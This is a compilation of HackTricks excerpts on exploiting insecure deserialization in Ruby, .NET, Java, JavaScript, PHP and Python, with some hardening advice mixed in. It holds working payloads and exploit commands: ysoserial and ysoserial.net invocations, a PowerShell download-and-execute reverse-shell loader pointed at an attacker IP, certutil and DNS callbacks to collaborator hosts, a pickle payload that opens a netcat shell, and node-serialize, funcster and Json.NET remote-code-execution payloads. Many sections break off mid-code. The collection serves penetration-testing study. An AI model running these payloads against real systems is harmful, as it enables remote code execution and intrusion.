# Deserialization — Tips

355 tips, payloads and methodology notes.

## **Ruby**

In Ruby, serialization is facilitated by two methods within the **marshal** library. The first method, known as **dump**, is used to transform an object into a byte stream. This process is referred to as serialization. Conversely, the second method, **load**, is employed to revert a byte stream back into an object, a process known as deserialization. For securing serialized objects, **Ruby employs HMAC (Hash-Based Message Authentication Code)**, ensuring the integrity and authenticity of the data. The key utilized for this purpose is stored in one of several possible locations: - `config/environment.rb` - `config/initializers/secret_token.rb` - `config/secrets.yml` - `/proc/self/environ` **Ruby 2.X generic deserialization to RCE gadget chain (more info in** [**https://www.elttam.com/blog/ruby-deserialization/**](https://www.elttam.com/blog/ruby-deserialization/)**)**: ```ruby #!/usr/bin/env ruby # Code from https://www.elttam.com/blog/ruby-deserialization/ class Gem::StubSpecification def initialize; end end stub_specification = Gem::StubSpecification.new stub_specification.instance_variable_set(:@loaded_from, "|id 1>&2")#RCE cmd must start with "|" and end with "1>&2" puts "STEP …
```

> Source: HackTricks

---

## Bootstrap Caching

This is not strictly a deserialization vulnerability, but it is a useful technique for abusing Bootsnap caching to turn an arbitrary file write in a Rails application into RCE. See the [original post](https://blog.convisoappsec.com/en/from-arbitrary-file-write-to-rce-in-restricted-rails-apps/) for the complete research. Below is a short summary of the steps detailed in the article for exploiting an arbitrary file write vulnerability by abusing Bootsnap caching: - Identify the Vulnerability and Environment The Rails app’s file upload functionality lets an attacker write files arbitrarily. Although the app runs with restrictions (only certain directories like tmp are writable due to Docker’s non-root user), this still allows writing to the Bootsnap cache directory (typically under tmp/cache/bootsnap). - Understand Bootsnap’s Cache Mechanism Bootsnap speeds up Rails boot times by caching compiled Ruby code, YAML, and JSON files. It stores cache files that include a cache key header (with fields like Ruby version, file size, mtime, compile options, etc.) followed by the compiled code. This header is used to validate the cache during app startup. - Gather File Metadata The attacker …

> Source: HackTricks

---

## Other libraries

This technique was taken[ **from this blog post**](https://github.blog/security/vulnerability-research/execute-commands-by-sending-json-learn-how-unsafe-deserialization-vulnerabilities-work-in-ruby-projects/?utm_source=pocket_shared). There are other Ruby libraries that can be used to serialize objects and therefore that could be abused to gain RCE during an insecure deserialization. The following table shows some of these libraries and the method they called of the loaded library whenever it's unserialized (function to abuse to get RCE basically): <table data-header-hidden><thead><tr><th width="179"></th><th width="146"></th><th></th></tr></thead><tbody><tr><td>Library</td><td>Input data</td><td>Kick-off method inside class</td></tr><tr><td>Marshal (Ruby)</td><td>Binary</td><td>_load</td></tr><tr><td>Oj</td><td>JSON</td><td>hash (class needs to be put into hash(map) as key)</td></tr><tr><td>Ox</td><td>XML</td><td>hash (class needs to be put into hash(map) as key)</td></tr><tr><td>Psych (Ruby)</td><td>YAML</td><td>hash (class needs to be put into hash(map) as key)init_with</td></tr><tr><td>JSON (Ruby)</td><td>JSON</td><td>json_create ([see notes regarding json_create at …

> Source: HackTricks

---

## Ruby .send() method

As explained in [**this archived vulnerability report**](https://web.archive.org/web/20260000000000id_/https://starlabs.sg/blog/2024/04-sending-myself-github-com-environment-variables-and-ghes-shell/), if unsanitized user input reaches the `.send()` method of a Ruby object, the method can **invoke another method** of that object with attacker-controlled arguments. For example, calling eval and then ruby code as second parameter will allow to execute arbitrary code: ```ruby <Object>.send('eval', '<user input with Ruby code>') == RCE ``` Moreover, if only one parameter of **`.send()`** is controlled by an attacker, as mentioned in the previous writeup, it's possible to call any method of the object that **doesn't need arguments** or whose arguments have **default values**.\ For this, it's possible to enumerate all the methods of the object to **find some interesting methods that fulfil those requirements**. ```ruby <Object>.send('<user_input>') # This code is taken from the original blog post # <Object> in this case is Repository ## Find methods with those requirements repo = Repository.find(1) # get first repo repo_methods = [ # get names of all methods accessible by Repository …
```

> Source: HackTricks

---

## Ruby _json pollution

When sending in a body some values not hashabled like an array they will be added into a new key called `_json`. However, It’s possible for an attacker to also set in the body a value called `_json` with the arbitrary values he wishes. Then, If the backend for example checks the veracity of a parameter but then also uses the `_json` parameter to perform some action, an authorisation bypass could be performed. Check more information in the [Ruby _json pollution page](ruby-_json-pollution.md).

> Source: HackTricks

---

## .Net

In the context of .Net, deserialization exploits operate in a manner akin to those found in Java, where gadgets are exploited to run specific code during the deserialization of an object.

> Source: HackTricks

---

## BlackBox

The search should target the Base64 encoded string **AAEAAAD/////** or any similar pattern that might undergo deserialization on the server-side, granting control over the type to be deserialized. This could include, but is not limited to, **JSON** or **XML** structures featuring `TypeObject` or `$type`.

> Source: HackTricks

---

## ysoserial.net

In this case you can use the tool [**ysoserial.net**](https://github.com/pwntester/ysoserial.net) in order to **create the deserialization exploits**. Once downloaded the git repository you should **compile the tool** using Visual Studio for example. If you want to learn about **how does ysoserial.net creates it's exploit** you can [**check this page where is explained the ObjectDataProvider gadget + ExpandedWrapper + Json.Net formatter**](basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md). The main options of **ysoserial.net** are: **`--gadget`**, **`--formatter`**, **`--output`** and **`--plugin`.** - **`--gadget`** used to indicate the gadget to abuse (indicate the class/function that will be abused during deserialization to execute commands). - **`--formatter`**, used to indicated the method to serialized the exploit (you need to know which library is using the back-end to deserialize the payload and use the same to serialize it) - **`--output`** used to indicate if you want the exploit in **raw** or **base64** encoded. _Note that **ysoserial.net** will **encode** the payload using **UTF-16LE** (encoding used by default on Windows) so if you …

> Source: HackTricks

---

## More ysoserial.net parameters

- `--minify` will provide a **smaller payload** (if possible) - `--raf -f Json.Net -c "anything"` This will indicate all the gadgets that can be used with a provided formatter (`Json.Net` in this case) - `--sf xml` you can **indicate a gadget** (`-g`)and ysoserial.net will search for formatters containing "xml" (case insensitive) **ysoserial examples** to create exploits: ```bash #Send ping ysoserial.exe -g ObjectDataProvider -f Json.Net -c "ping -n 5 10.10.14.44" -o base64 #Timing #I tried using ping and timeout but there wasn't any difference in the response timing from the web server #DNS/HTTP request ysoserial.exe -g ObjectDataProvider -f Json.Net -c "nslookup sb7jkgm6onw1ymw0867mzm2r0i68ux.burpcollaborator.net" -o base64 ysoserial.exe -g ObjectDataProvider -f Json.Net -c "certutil -urlcache -split -f http://rfaqfsze4tl7hhkt5jtp53a1fsli97.burpcollaborator.net/a a" -o base64 #Reverse shell #Create shell command in linux echo -n "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.44/shell.ps1')" | iconv -t UTF-16LE | base64 -w0 #Create exploit using the created B64 shellcode ysoserial.exe -g ObjectDataProvider -f Json.Net -c "powershell -EncodedCommand …
```

> Source: HackTricks

---

## Basic Information

**Serialization** is understood as the method of converting an object into a format that can be preserved, with the intent of either storing the object or transmitting it as part of a communication process. This technique is commonly employed to ensure that the object can be recreated at a later time, maintaining its structure and state. **Deserialization**, conversely, is the process that counteracts serialization. It involves taking data that has been structured in a specific format and reconstructing it back into an object. Deserialization can be dangerous because it potentially **allows attackers to manipulate the serialized data to execute harmful code** or cause unexpected behavior in the application during the object reconstruction process.

> Source: HackTricks

---

## JMS - Java Message Service

> The **Java Message Service** (**JMS**) API is a Java message-oriented middleware API for sending messages between two or more clients. It is an implementation to handle the producer–consumer problem. JMS is a part of the Java Platform, Enterprise Edition (Java EE), and was defined by a specification developed at Sun Microsystems, but which has since been guided by the Java Community Process. It is a messaging standard that allows application components based on Java EE to create, send, receive, and read messages. It allows the communication between different components of a distributed application to be loosely coupled, reliable, and asynchronous. (From [Wikipedia](https://en.wikipedia.org/wiki/Java_Message_Service)).

> Source: HackTricks

---

## JMS - Java Message Service — Exploitation

So, basically there are a **bunch of services using JMS on a dangerous way**. Therefore, if you have **enough privileges** to send messages to this services (usually you will need valid credentials) you could be able to send **malicious objects serialized that will be deserialized by the consumer/subscriber**.\ This means that in this exploitation all the **clients that are going to use that message will get infected**. You should remember that even if a service is vulnerable (because it's insecurely deserializing user input) you still need to find valid gadgets to exploit the vulnerability. The tool [JMET](https://github.com/matthiaskaiser/jmet) was created to **connect and attack this services sending several malicious objects serialized using known gadgets**. These exploits will work if the service is still vulnerable and if any of the used gadgets is inside the vulnerable application.

> Source: HackTricks

---

## Products

There are several products using this middleware to send messages: .png>) .png>)

> Source: HackTricks

---

## Java - HTTP

In Java, **deserialization callbacks are executed during the process of deserialization**. This execution can be exploited by attackers who craft malicious payloads that trigger these callbacks, leading to potential execution of harmful actions.

> Source: HackTricks

---

## **ysoserial**

The main tool to exploit Java deserializations is [**ysoserial**](https://github.com/frohoff/ysoserial) ([**download here**](https://jitpack.io/com/github/frohoff/ysoserial/master-SNAPSHOT/ysoserial-master-SNAPSHOT.jar)). You can also consider using [**ysoseral-modified**](https://github.com/pimps/ysoserial-modified) which will allow you to use complex commands (with pipes for example).\ Note that this tool is **focused** on exploiting **`ObjectInputStream`**.\ I would **start using the "URLDNS"** payload **before a RCE** payload to test if the injection is possible. Anyway, note that maybe the "URLDNS" payload is not working but other RCE payload is. ```bash # PoC to make the application perform a DNS req java -jar ysoserial-master-SNAPSHOT.jar URLDNS http://b7j40108s43ysmdpplgd3b7rdij87x.burpcollaborator.net > payload # PoC RCE in Windows # Ping java -jar ysoserial-master-SNAPSHOT.jar CommonsCollections5 'cmd /c ping -n 5 127.0.0.1' > payload # Time, I noticed the response too longer when this was used java -jar ysoserial-master-SNAPSHOT.jar CommonsCollections4 "cmd /c timeout 5" > payload # Create File java -jar ysoserial-master-SNAPSHOT.jar CommonsCollections4 "cmd /c echo …
```

> Source: HackTricks

---

## marshalsec

[**marshalsec** ](https://github.com/mbechler/marshalsec)can be used to generate payloads to exploit different **Json** and **Yml** serialization libraries in Java.\ In order to compile the project I needed to **add** this **dependencies** to `pom.xml`:

```html
<dependency> <groupId>javax.activation</groupId> <artifactId>activation</artifactId> <version>1.1.1</version> </dependency> <dependency> <groupId>com.sun.jndi</groupId> <artifactId>rmiregistry</artifactId> <version>1.2.1</version> <type>pom</type> </dependency>
```

**Install maven**, and **compile** the project:

```bash
sudo apt-get install maven mvn clean package -DskipTests
```

> Source: HackTricks

---

## Black Box Test

Using the Burp extension [**gadgetprobe**](java-dns-deserialization-and-gadgetprobe.md) you can identify **which libraries are available** (and even the versions). With this information it could be **easier to choose a payload** to exploit the vulnerability.\ [**Read this to learn more about GadgetProbe**](java-dns-deserialization-and-gadgetprobe.md#gadgetprobe)**.**\ GadgetProbe is focused on **`ObjectInputStream` deserializations**. Using Burp extension [**Java Deserialization Scanner**](java-dns-deserialization-and-gadgetprobe.md#java-deserialization-scanner) you can **identify vulnerable libraries** exploitable with ysoserial and **exploit** them.\ [**Read this to learn more about Java Deserialization Scanner.**](java-dns-deserialization-and-gadgetprobe.md#java-deserialization-scanner)\ Java Deserialization Scanner is focused on **`ObjectInputStream`** deserializations. You can also use [**Freddy**](https://github.com/nccgroup/freddy) to **detect deserializations** vulnerabilities in **Burp**. This plugin will detect **not only `ObjectInputStream`** related vulnerabilities but **also** vulns from **Json** an **Yml** deserialization libraries. In active mode, it will try to …

> Source: HackTricks

---

## SignedObject-gated deserialization and pre-auth reachability

Modern codebases sometimes wrap deserialization with `java.security.SignedObject` and validate a signature before calling `getObject()` (which deserializes the inner object). This prevents arbitrary top-level gadget classes but can still be exploitable if an attacker can obtain a valid signature (e.g., private-key compromise or a signing oracle). Additionally, error-handling flows may mint session-bound tokens for unauthenticated users, exposing otherwise protected sinks pre-auth. For a concrete case study with requests, IoCs, and hardening guidance, see:

> Source: HackTricks

---

## White Box Test

You can check if there is installed any application with known vulnerabilities.

```bash
find . -iname "*commons*collection*" grep -R InvokeTransformer .
```

You could try to **check all the libraries** known to be vulnerable and that [**Ysoserial** ](https://github.com/frohoff/ysoserial)can provide an exploit for. Or you could check the libraries indicated on [Java-Deserialization-Cheat-Sheet](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet#genson-json).\ You could also use [**gadgetinspector**](https://github.com/JackOfMostTrades/gadgetinspector) to search for possible gadget chains that can be exploited.\ When running **Gadget Inspector** (after building it), expect many warnings and errors while it analyzes the target and let it finish. It writes its findings to _gadgetinspector/gadget-results/gadget-chains-year-month-day-hour-min.txt_. Note that **Gadget Inspector does not create an exploit, and its results may contain false positives**.

> Source: HackTricks

---

## Black Box

For black box testing, look for specific **signatures or "Magic Bytes"** that denote java serialized objects (originating from `ObjectInputStream`): - Hexadecimal pattern: `AC ED 00 05`. - Base64 pattern: `rO0`. - HTTP response headers with `Content-type` set to `application/x-java-serialized-object`. - Hexadecimal pattern indicating prior compression: `1F 8B 08 00`. - Base64 pattern indicating prior compression: `H4sIA`. - Web files with the `.faces` extension and the `faces.ViewState` parameter. Discovering these patterns in a web application should prompt an examination as detailed in the [post about Java JSF ViewState Deserialization](java-jsf-viewstate-.faces-deserialization.md).

```
javax.faces.ViewState=rO0ABXVyABNbTGphdmEubGFuZy5PYmplY3Q7kM5YnxBzKWwCAAB4cAAAAAJwdAAML2xvZ2luLnhodG1s
```

> Source: HackTricks

---

## White Box

To identify potential serialization vulnerabilities in the codebase search for: - Classes that implement the `Serializable` interface. - Usage of `java.io.ObjectInputStream`, `readObject`, `readUnshare` functions. Pay extra attention to: - `XMLDecoder` utilized with parameters defined by external users. - `XStream`'s `fromXML` method, especially if the XStream version is less than or equal to 1.46, as it is susceptible to serialization issues. - `ObjectInputStream` coupled with the `readObject` method. - Implementation of methods such as `readObject`, `readObjectNodData`, `readResolve`, or `readExternal`. - `ObjectInputStream.readUnshared`. - General use of `Serializable`.

> Source: HackTricks

---

## **Enhancing Deserialization Security in Java**

**Customizing `java.io.ObjectInputStream`** is a practical approach for securing deserialization processes. This method is suitable when: - The deserialization code is under your control. - The classes expected for deserialization are known. Override the **`resolveClass()`** method to limit deserialization to allowed classes only. This prevents deserialization of any class except those explicitly permitted, such as in the following example that restricts deserialization to the `Bicycle` class only:

```java
// Code from https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html public class LookAheadObjectInputStream extends ObjectInputStream { public LookAheadObjectInputStream(InputStream inputStream) throws IOException { super(inputStream); } /** * Only deserialize instances of our expected Bicycle class */ @Override protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException { if (!desc.getName().equals(Bicycle.class.getName())) { throw new InvalidClassException("Unauthorized deserialization attempt", desc.getName()); } return super.resolveClass(desc); } }
```

**Using a Java Agent for Security Enhancement** offers a …

> Source: HackTricks

---

## Avoid Serialization of a class that need to implements Serializable

In scenarios where certain **objects must implement the `Serializable`** interface due to class hierarchy, there's a risk of unintentional deserialization. To prevent this, ensure these objects are non-deserializable by defining a `final` `readObject()` method that consistently throws an exception, as shown below:

```java
private final void readObject(ObjectInputStream in) throws java.io.IOException { throw new java.io.IOException("Cannot be deserialized"); }
```

> Source: HackTricks

---

## Transient objects

A class that implements `Serializable` can implement as `transient` any object inside the class that shouldn't be serializable. For example:

```java
public class myAccount implements Serializable { private transient double profit; // declared transient private transient double margin; // declared transient
```

> Source: HackTricks

---

## Java - HTTP — Why

Java uses a lot serialization for various purposes like: - **HTTP requests**: Serialization is widely employed in the management of parameters, ViewState, cookies, etc. - **RMI (Remote Method Invocation)**: The Java RMI protocol, which relies entirely on serialization, is a cornerstone for remote communication in Java applications. - **RMI over HTTP**: This method is commonly used by Java-based thick client web applications, utilizing serialization for all object communications. - **JMX (Java Management Extensions)**: JMX utilizes serialization for transmitting objects over the network. - **Custom Protocols**: In Java, the standard practice involves the transmission of raw Java objects, which will be demonstrated in upcoming exploit examples.

> Source: HackTricks

---

## JS Magic Functions

JS **doesn't have "magic" functions** like PHP or Python that are going to be executed just for creating an object. But it has some **functions** that are **frequently used even without directly calling them** such as **`toString`**, **`valueOf`**, **`toJSON`**.\ If abusing a deserialization you can **compromise these functions to execute other code** (potentially abusing prototype pollutions) you could execute arbitrary code when they are called. Another **"magic" way to call a function** without calling it directly is by **compromising an object that is returned by an async function** (promise). Because, if you **transform** that **return object** in another **promise** with a **property** called **"then" of type function**, it will be **executed** just because it's returned by another promise. _Follow_ [_**this link**_](https://blog.huli.tw/2022/07/11/en/googlectf-2022-horkos-writeup/) _for more info._ ```javascript // If you can compromise p (returned object) to be a promise // it will be executed just because it's the return object of an async function: async function test_resolve() { const p = new Promise((resolve) => { console.log("hello") resolve() }) return p } async …
```

> Source: HackTricks

---

## [**serialize-javascript**](https://www.npmjs.com/package/serialize-javascript)

The **serialize-javascript** package is designed exclusively for serialization purposes, lacking any built-in deserialization capabilities. Users are responsible for implementing their own method for deserialization. A direct use of `eval` is suggested by the official example for deserializing serialized data:

```javascript
function deserialize(serializedJavascript) { return eval("(" + serializedJavascript + ")") }
```

If this function is used to deserialize objects you can **easily exploit it**:

```javascript
var serialize = require("serialize-javascript") //Serialization var test = serialize(function () { return "Hello world!" }) console.log(test) //function() { return "Hello world!" } //Deserialization var test = "function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) }); }()" deserialize(test)
```

The same research also discusses why implementing deserialization with `eval` makes this otherwise serialization-only library exploitable.

> Source: HackTricks

---

## [funcster](https://www.npmjs.com/package/funcster)

A noteworthy aspect of **funcster** is the inaccessibility of **standard built-in objects**; they fall outside the accessible scope. This restriction prevents the execution of code that attempts to invoke methods on built-in objects, leading to exceptions such as `"ReferenceError: console is not defined"` when commands like `console.log()` or `require(something)` are used. Despite this limitation, restoration of full access to the global context, including all standard built-in objects, is possible through a specific approach. By leveraging the global context directly, one can bypass this restriction. For instance, access can be re-established using the following snippet: ```javascript funcster = require("funcster") //Serialization var test = funcster.serialize(function () { return "Hello world!" }) console.log(test) // { __js_function: 'function(){return"Hello world!"}' } //Deserialization with auto-execution var desertest1 = { __js_function: 'function(){return "Hello world!"}()' } funcster.deepDeserialize(desertest1) var desertest2 = { __js_function: 'this.constructor.constructor("console.log(1111)")()', } funcster.deepDeserialize(desertest2) var desertest3 = { __js_function: …
```

> Source: HackTricks

---

## [node-serialize](https://www.npmjs.com/package/node-serialize)

This library allows to serialise functions. Example:

```javascript
var y = { rce: function () { require("child_process").exec("ls /", function (error, stdout, stderr) { console.log(stdout) }) }, } var serialize = require("node-serialize") var payload_serialized = serialize.serialize(y) console.log("Serialized: \n" + payload_serialized)
```

The **serialised object** will looks like:

```bash
{"rce":"_$$ND_FUNC$$_function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) })}"}
```

You can see in the example that when a function is serialized the `_$$ND_FUNC$$_` flag is appended to the serialized object. Inside the file `node-serialize/lib/serialize.js` you can find the same flag and how the code is using it. .png>) .png>) As you may see in the last chunk of code, **if the flag is found** `eval` is used to deserialize the function, so basically **user input if being used inside the `eval` function**. However, **just serialising** a function **won't execute it** as it would be necessary that some part of the code is **calling `y.rce`** in our example and that's highly **unlikable**.\ Anyway, you could just **modify the serialised object** …

> Source: HackTricks

---

## `__proto__` and `prototype` pollution

If you want to learn about this technique **take a look to the following tutorial**:

> Source: HackTricks

---

## PHP

In PHP, specific magic methods are utilized during the serialization and deserialization processes: - `__sleep`: Invoked when an object is being serialized. This method should return an array of the names of all properties of the object that should be serialized. It's commonly used to commit pending data or perform similar cleanup tasks. - `__wakeup`: Called when an object is being deserialized. It's used to reestablish any database connections that may have been lost during serialization and perform other reinitialization tasks. - `__unserialize`: This method is called instead of `__wakeup` (if it exists) when an object is being deserialized. It gives more control over the deserialization process compared to `__wakeup`. - `__destruct`: This method is called when an object is about to be destroyed or when the script ends. It's typically used for cleanup tasks, like closing file handles or database connections. - `__toString`: This method allows an object to be treated as a string. It can be used for reading a file or other tasks based on the function calls within it, effectively providing a textual representation of the object. ```php <?php class test { public $s = "This is a …
```

> Source: HackTricks

---

## Laravel Livewire Hydration Chains

Livewire 3 synthesizers can be coerced into instantiating arbitrary gadget graphs (with or without `APP_KEY`) to reach Laravel Queueable/SerializableClosure sinks:

> Source: HackTricks

---

## PHP Deserial + Autoload Classes

You could abuse the PHP autoload functionality to load arbitrary php files and more:

> Source: HackTricks

---

## PHPGGC (ysoserial for PHP)

[**PHPGGC**](https://github.com/ambionics/phpggc) can help you generating payloads to abuse PHP deserializations.\ Note than in several cases you **won't be able to find a way to abuse a deserialization in the source code** of the application but you may be able to **abuse the code of external PHP extensions.**\ So, if you can, check the `phpinfo()` of the server and **search on the internet** (an even on the **gadgets** of **PHPGGC**) some possible gadget you could abuse.

> Source: HackTricks

---

## Preventing PHP Object Injection with `allowed_classes`

> [!INFO] > Support for the **second argument** of `unserialize()` (the `$options` array) was added in **PHP 7.0**. On older versions the function only accepts the serialized string, making it impossible to restrict which classes may be instantiated. `unserialize()` will **instantiate every class** it finds inside the serialized stream unless told otherwise. Since PHP 7 the behaviour can be restricted with the [`allowed_classes`](https://www.php.net/manual/en/function.unserialize.php) option:

```php
// NEVER DO THIS – full object instantiation $object = unserialize($userControlledData); // SAFER – disable object instantiation completely $object = unserialize($userControlledData, [ 'allowed_classes' => false // no classes may be created ]); // Granular – only allow a strict white-list of models $object = unserialize($userControlledData, [ 'allowed_classes' => [MyModel::class, DateTime::class] ]);
```

If **`allowed_classes` is omitted _or_ the code runs on PHP < 7.0**, the call becomes **dangerous** as an attacker can craft a payload that abuses magic methods such as `__wakeup()` or `__destruct()` to achieve Remote Code Execution (RCE).

> Source: HackTricks

---

## Serializing Referenced Values

If for some reason you want to serialize a value as a **reference to another value serialized** you can:

```php
<?php class AClass { public $param1; public $param2; } $o = new WeirdGreeting; $o->param1 =& $o->param22; $o->param = "PARAM"; $ser=serialize($o);
```

> Source: HackTricks

---

## phar:// metadata deserialization

If you have found a LFI that is just reading the file and not executing the php code inside of it, for example using functions like _**file_get_contents(), fopen(), file() or file_exists(), md5_file(), filemtime() or filesize()**_**.** You can try to abuse a **deserialization** occurring when **reading** a **file** using the **phar** protocol.\ For more information read the following post:

> Source: HackTricks

---

## **Pickle**

When the object gets unpickle, the function \_\_\_reduce\_\_\_ will be executed.\ When exploited, server could return an error.

```python
import pickle, os, base64 class P(object): def __reduce__(self): return (os.system,("netcat -c '/bin/bash -i' -l -p 1234 ",)) print(base64.b64encode(pickle.dumps(P())))
```

Before checking the bypass technique, try using `print(base64.b64encode(pickle.dumps(P(),2)))` to generate an object that is compatible with python2 if you're running python3. For more information about escaping from **pickle jails** check:

> Source: HackTricks

---

## Yaml **&** jsonpickle

The following page present the technique to **abuse an unsafe deserialization in yamls** python libraries and finishes with a tool that can be used to generate RCE deserialization payload for **Pickle, PyYAML, jsonpickle and ruamel.yaml**:

> Source: HackTricks

---

## Basic .NET Deserialization (ObjectDataProvider, ExpandedWrapper, and Json.NET)

This page explains **how the `ObjectDataProvider` gadget can be exploited** to obtain RCE and **how `Json.NET` and `XmlSerializer` can be abused** with that gadget.

> Source: HackTricks

---

## Building / Installing YSoNet

If no pre-compiled binaries are available under *Actions ➜ Artifacts* / *Releases*, the following **PowerShell** one-liner will set up a build environment, clone the repository and compile everything in *Release* mode:

```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1')); choco install visualstudio2022community visualstudio2022-workload-nativedesktop msbuild.communitytasks nuget.commandline git --yes; git clone https://github.com/irsdl/ysonet cd ysonet nuget restore ysonet.sln msbuild ysonet.sln -p:Configuration=Release
```

The compiled `ysonet.exe` can then be found under `ysonet/bin/Release/`.

> Source: HackTricks

---

## ExpandedWrapper

In some vulnerable paths, the **object** is deserialized as an _**ObjectDataProvider**_ instance. In the historical DotNetNuke case, for example, `XmlSerializer` deserialized an attacker-selected type resolved with `GetType`. The serializer otherwise has **no knowledge of the type wrapped** by the _ObjectDataProvider_ instance, such as `Process`. `ExpandedWrapper` lets code **specify the types of objects encapsulated** in an instance. It can therefore encapsulate a source object (`ObjectDataProvider`) in a new object type while exposing the required properties (`ObjectDataProvider.MethodName` and `ObjectDataProvider.MethodParameters`). In the scenario above, an **`ExpandedWrapper` containing `ObjectDataProvider`** causes deserialization to construct the `ObjectDataProvider` and execute the method indicated by _**MethodName**_. You can check this wrapper with the following code: C# demo: ExpandedWrapper encapsulating ObjectDataProvider ```csharp using System.Windows.Data; using System.Diagnostics; using System.Data.Services.Internal; namespace ODPCustomSerialExample { class Program { static void Main(string[] args) { ExpandedWrapper<Process, ObjectDataProvider> myExpWrap = new …
```

> Source: HackTricks

---

## XmlSerializer + ExpandedWrapper in real targets

A very common vulnerable pattern is something like: ```csharp Type t = Type.GetType(attackerControlledType); XmlSerializer xs = new XmlSerializer(t); object obj = xs.Deserialize(reader); ``` If the attacker controls both the **type name** and the **XML body**, `ExpandedWrapper<..., ObjectDataProvider>` can make `XmlSerializer` materialise an `ObjectDataProvider` in `ProjectedProperty0`. This is why **ExpandedWrapper** keeps showing up in real-world .NET deserialization bugs: the vulnerable code does **not** need to deserialize `Process` or `ObjectDataProvider` directly, it only needs to let the attacker pick a root type that `XmlSerializer` can instantiate. A practical example is the historical **DotNetNuke `DNNPersonalization`** cookie bug, where attacker-controlled XML was deserialized after resolving the type with `Type.GetType(...)`. A minimal payload shape looks like: ```xml <profile> <item key="name1:key1" type="System.Data.Services.Internal.ExpandedWrapper`2[[DotNetNuke.Common.Utilities.FileSystemUtils],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, …
```

> Source: HackTricks

---

## Json.Net

Json.NET can serialize and deserialize .NET objects. If a vulnerable configuration accepts attacker-controlled type metadata and materializes the `ObjectDataProvider` gadget, deserialization can therefore lead to **RCE**.

> Source: HackTricks

---

## Abusing Json.Net

Using [ysoserial.net](https://github.com/pwntester/ysoserial.net) I created the exploit: ```text ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe" { '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35', 'MethodName':'Start', 'MethodParameters':{ '$type':'System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089', '$values':['cmd', '/c calc.exe'] }, 'ObjectInstance':{'$type':'System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089'} } ``` The following code can be used to **test the exploit**; successful execution launches Calculator: C# demo: Json.NET ObjectDataProvider exploitation PoC ```csharp using System; using System.Text; using Newtonsoft.Json; namespace DeserializationTests { class Program { static void Main(string[] args) { //Declare exploit string userdata = @"{ '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35', 'MethodName':'Start', 'MethodParameters':{ '$type':'System.Collections.ArrayList, …
```

> Source: HackTricks

---

## Json.NET exploitation prerequisites

Before assuming that `$type` is enough for RCE, quickly verify these conditions: - The application must deserialize **attacker-controlled JSON** with `TypeNameHandling` different from `None` (`Auto`, `Objects`, or `All` are the usual dangerous values). - If the target uses a restrictive `SerializationBinder` / `ISerializationBinder`, arbitrary gadget resolution may be blocked even when `TypeNameHandling` is enabled. - `ObjectDataProvider` is a **WPF gadget** from `PresentationFramework.dll`, so it is much more common in **Windows / .NET Framework / desktop-enabled** targets than in minimal ASP.NET Core deployments. - If the sink deserializes into a fixed DTO and never honours attacker-controlled type metadata, switch to another gadget or another formatter instead of forcing `ObjectDataProvider`.

> Source: HackTricks

---

## Json.Net example

The following example shows how to **serialize and deserialize** an object with this library: C# demo: Json.NET serialize/deserialize

```csharp
using System; using Newtonsoft.Json; using System.Diagnostics; using System.Collections.Generic; namespace DeserializationTests { public class Account { public string Email { get; set; } public bool Active { get; set; } public DateTime CreatedDate { get; set; } public IList<string> Roles { get; set; } } class Program { static void Main(string[] args) { Account account = new Account { Email = "james@example.com", Active = true, CreatedDate = new DateTime(2013, 1, 20, 0, 0, 0, DateTimeKind.Utc), Roles = new List<string> { "User", "Admin" } }; //Serialize the object and print it string json = JsonConvert.SerializeObject(account); Console.WriteLine(json); //{"Email":"james@example.com","Active":true,"CreatedDate":"2013-01-20T00:00:00Z","Roles":["User","Admin"]} //Deserialize it Account desaccount = JsonConvert.DeserializeObject<Account>(json); Console.WriteLine(desaccount.Email); } } }
```

> Source: HackTricks

---

## ObjectDataProvider Gadget

The documentation describes `ObjectDataProvider` as a wrapper that creates an object suitable for use as a binding source. Its security-relevant behavior is that it can **wrap an arbitrary object**, use _**MethodParameters**_ to **set parameters**, and use **MethodName** to invoke a method on that object. If a serializer reconstructs these properties, setting them can cause the wrapped **object** to **execute a method with attacker-controlled parameters during deserialization**.

> Source: HackTricks

---

## **How is this possible**

The **System.Windows.Data** namespace, found within the **PresentationFramework.dll** at `C:\Windows\Microsoft.NET\Framework\v4.0.30319\WPF`, is where the ObjectDataProvider is defined and implemented. Using [**dnSpy**](https://github.com/0xd4d/dnSpy) you can **inspect the code** of the class we are interested in. In the image below we are seeing the code of **PresentationFramework.dll --> System.Windows.Data --> ObjectDataProvider --> Method name** .png>) When `MethodName` is set, `base.Refresh()` is called. The following image shows that path: .png>) Next, `this.BeginQuery()` runs. `ObjectDataProvider` overrides `BeginQuery` as shown below: .png>) At the end of the code, it calls `this.QueryWorker(null)`. The next image shows the relevant execution path: .png>) This is not the complete `QueryWorker` function, but it shows the important part: **`this.InvokeMethodOnInstance(out ex);`**, where the configured method is invoked. The following code demonstrates that setting _**MethodName**_ triggers execution: C# demo: ObjectDataProvider triggers Process.Start ```csharp using System.Windows.Data; using System.Diagnostics; namespace ODPCustomSerialExample { class Program { static void …
```

> Source: HackTricks

---

## Real‑world sink: Sitecore convertToRuntimeHtml → BinaryFormatter

